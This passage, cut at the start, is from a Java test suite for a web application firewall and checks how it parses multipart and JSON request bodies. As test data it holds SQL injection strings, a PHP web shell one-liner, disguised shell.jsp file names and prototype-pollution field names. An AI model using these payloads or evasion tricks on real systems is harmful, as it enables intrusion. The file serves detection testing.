        assertNull(sent("POST", type, (large + "--b--\r\n").getBytes(), monitor));
    }

    @Test
    void requestsWithoutHeadersAreChecked() {
        java.util.Map<String, String> unnamed = new java.util.HashMap<>();
        unnamed.put("Content-Type", null);
        for (java.util.Map<String, String> headers : java.util.Arrays.asList(null, unnamed)) {
            for (String body : new String[]{"{\"q\":\"1 OR 1=1\"}", "hi"}) {
                AiwafRequest request = new AiwafRequest("POST", "/x", "203.0.113.5", "US", headers, Map.of(), 0, java.util.Set.of(), body);
                assertEquals(body.equals("hi") ? null : "sql_breakout_numeric", SqlInjectionCore.inspect(request, new AiwafConfig()));
            }
        }
    }

    @Test
    void aQuotedFileNameMakesNoFile() {
        String part = "--b\r\nContent-Disposition: form-data; name=\"role\"%s\r\n\r\nadmin\r\n--b--\r\n";
        assertTrue(RouteSchemaCore.multipartFields(part.formatted("; x=\"; filename=a\"")).toString().contains("value=\"admin\""));
        assertTrue(RouteSchemaCore.multipartFields(part.formatted("; filename=\"a\"")).toString().contains("value=null"));
    }

    private static String inspectForm(String headers, String value) throws Exception {
        var request = new org.springframework.mock.web.MockHttpServletRequest("PUT", "/x");
        request.setContentType("multipart/form-data; boundary=b");
        request.setContent(("--b\r\n" + headers + "\r\n\r\n" + value + "\r\n--b--\r\n").getBytes(StandardCharsets.UTF_8));
        AiwafConfig config = new AiwafConfig();
        var read = BufferedServletRequest.prepare(request, config);
        return SqlInjectionCore.inspect(ServletRequestMapper.from(read.request(), java.util.Set.of(), config, read.preview()), config);
    }

    @Test
    void anEncodedTextFieldIsRefused() throws Exception {
        String field = "Content-Disposition: form-data; name=\"q\"";
        assertEquals("payload_inspection_limit", inspectForm(field + "\r\nContent-Transfer-Encoding: base64", "eA=="));
        assertEquals("payload_inspection_limit", inspectForm(field + "\r\ncontent-transfer-encoding: Quoted-Printable", "x"));
        assertNull(inspectForm(field + "\r\nContent-Transfer-Encoding: 8bit", "hello"));
        assertNull(inspectForm(field + "; filename=\"a.bin\"\r\nContent-Transfer-Encoding: base64", "eA=="));
    }

    @Test
    void aQuotedNameDoesNotHideTheRealOne() throws Exception {
        String field = "Content-Disposition: form-data; x=\"; name=zzz; \"; name=\"%s\"";
        assertEquals("rce_prototype_pollution", inspectForm(field.formatted("__proto__[a]"), "x"));
        assertEquals("role", MultipartPreview.param(field.formatted("role"), "name"));
        assertEquals("a", MultipartPreview.param("Content-Disposition: form-data; name=a", "name"));
        assertNull(MultipartPreview.param("Content-Disposition: form-data; filename=\"name=a\"", "name"));
        assertEquals("payload_inspection_limit",
                inspectForm("Content-Disposition: form-data; x=\"\\\"; name=\"q\"; y=\"; name=\"role\"", "x"));
    }

    @Test
    void aFieldNameThatParsersReadDifferentlyIsRefused() throws Exception {
        String field = "Content-Disposition: form-data; name=\"q\"";
        for (String headers : List.of(field + "; name*=UTF-8''role", field + "; name*=UTF-8''__proto__%5Ba%5D",
                "Content-Disposition: form-data; name*0=ro; name*1=le",
                "Content-Disposition: form-data; name=a\"; name=\"x\\\"; name=__proto__[a]",
                field + "; NAME =\"__proto__[a]\"", "Content-Disposition: form-data;\r\n name=\"__proto__[a]\"",
                field + "\r\n\t; name=\"role\"",
                field + "\r\nContent-Disposition: form-data; name=\"__proto__[a]\"")) {
            assertEquals("payload_inspection_limit", inspectForm(headers, "x"), headers);
        }
        assertNull(inspectForm("Content-Disposition: form-data; name=\"a; name*=b\"", "x"));
        assertNull(inspectForm(field + "; filename=\"a.txt\"; filename*=UTF-8''a.txt", "x"));
        assertNull(inspectForm(field + "; filename=\"a\\\"b.txt\"", "x"));
    }

    @Test
    void everyPartsNamesAreCheckedHoweverFarIn() throws Exception {
        for (MockPart first : new MockPart[]{field("text", "hello wor ".repeat(3_300)), field("text", "hello wor ".repeat(6_500)), new MockPart("a", "a.bin", new byte[70_000])}) {
            assertNull(upload(first, new MockPart("file", "photo.jpg", "x".getBytes())));
            assertEquals("rce_script_upload", upload(first, new MockPart("file", "shell.jsp", "x".getBytes())));
            assertEquals("rce_prototype_pollution", upload(first, new MockPart("__proto__[a]", "x.png", "x".getBytes())));
        }
        assertEquals("rce_php", upload(field("text", "hello wor ".repeat(3_300)), new MockPart("file", "a.jpg", "<?php system($_GET['c']); ?>".getBytes())));
        MockPart[] many = new MockPart[1025];
        java.util.Arrays.fill(many, new MockPart("a", "a.txt", "x".getBytes()));
        assertEquals("payload_inspection_limit", upload(many));
        assertNull(upload(java.util.Arrays.copyOf(many, 1024)));
        java.util.Arrays.fill(many, new MockPart("a", "a".repeat(1_000) + ".txt", "x".getBytes()));
        assertEquals("payload_inspection_limit", upload(java.util.Arrays.copyOf(many, 200)));

        // The same in a form the container left unread.
        String raw = "--b\r\nContent-Disposition: form-data; name=\"a\"; filename=\"a.bin\"\r\n\r\n" + "a".repeat(70_000) + "\r\n--b\r\nContent-Disposition: form-data; %s\r\n\r\nx\r\n--b--\r\n";
        for (String[] check : new String[][]{{"name=\"q\"; filename=\"shell.jsp\"", "rce_script_upload"}, {"name=\"__proto__[a]\"; filename=\"x.png\"", "rce_prototype_pollution"}, {"name=\"q\"; filename=\"x.png\"", null}}) {
            String preview = MultipartPreview.read("multipart/form-data; boundary=b", String.format(raw, check[0]).getBytes(StandardCharsets.ISO_8859_1), 65_536, false);
            assertEquals(check[1], SqlInjectionCore.inspectQueryAndBody(java.util.Map.of(), preview, 65_536), check[0]);
        }
    }

    @Test
    void namesInAFormAreCheckedAsTheApplicationGetsThem() throws Exception {
        String field = "Content-Disposition: form-data; name=\"q\"; ";
        for (String name : List.of("filename*=UTF-8''shell.jsp", "filename=\"a.txt\"; filename*=UTF-8''shell%2Ejsp",
                "filename=\"=?utf-8?B?c2hlbGwuanNw?=\"", "filename=\"=?utf-8?Q?shell=2E?= =?utf-8?q?jsp?=\"",
                "filename=\"shell.jsp\u0001\"", "filename=\"shell.jsp\t\"", "filename=\"shell.jsp\u00a0\"", "filename=\"a\\\".jsp\"", "filename=\"a;b.jsp\"",
                "filename=\"shell.jsp)\"", "filename=\"shell.js(p\"", "filename=\"shell.jsp/\"", "filename=\"shell.jsp_\"", "filename=\"shell.js\u1d56\"")) {
            assertEquals("rce_script_upload", inspectForm(field + name, "x"), name);
        }
        for (String headers : List.of(field + "filename*0=\"shell.j\"; filename*1=\"sp\"", field + "filename*=utf-7''shell.jsp", field + "filename=\"a\"b.jsp\"", field + "filename=\"a\"b.jsp\"; x=\"", field + "filename=\"a\";b.jsp\"",
                field + "filename=a; ".repeat(17), field + "filename=\"" + "a".repeat(5000) + "\"",
                field + "filename=\"=?no-such-set?B?eA==?=\"", "Content-Disposition: form-data; name=\"=?utf-8?B?X19wcm90b19fW2Fd?=\"")) {
            assertEquals("payload_inspection_limit", inspectForm(headers, "x"), headers);
        }
        String sql = "1' UNION SELECT password FROM users--";
        for (String headers : List.of("Content-Disposition: form-data; name=\"" + sql + "\"",
                "Content-Disposition: form-data; name=\"" + sql + "\"; filename=\"a.txt\"", field + "filename=\"" + sql + "\"")) {
            assertEquals("sql_breakout_single_quote", inspectForm(headers, "x"), headers);
        }
        for (String name : List.of("user[address][0]", "it's mine.txt", "John's report -- final (2).pdf", "Drop table instructions.docx",
                "r\u00e9sum\u00e9 \u2013 2024.pdf", "50% off.png", "C:\\Users\\me\\a.txt", "#1 'best' photo.jpg", "what=?.txt")) {
            assertNull(inspectForm("Content-Disposition: form-data; name=\"" + name + "\"", "x"), name);
            assertNull(inspectForm(field + "filename=\"" + name + "\"; filename*=UTF-8''r%C3%A9sum%C3%A9.pdf", "x"), name);
            assertNull(inspectForm(field + "filename=\"=?UTF-8?B?" + java.util.Base64.getEncoder().encodeToString(name.getBytes(StandardCharsets.UTF_8)) + "?=\"", "x"), name);
        }
    }

    @Test
    void unquotedJsonValuesAreCheckedAlone() {
        for (String space : List.of("\u000b", "\u00a0")) {
            assertEquals("sql_breakout_numeric", SqlInjectionCore.inspectQueryAndBody(null, "{q:1" + space + "OR" + space + "2>1}", 65536));
            assertNull(SqlInjectionCore.inspectQueryAndBody(null, "{q:12" + space + "km}", 65536));
        }
    }
}
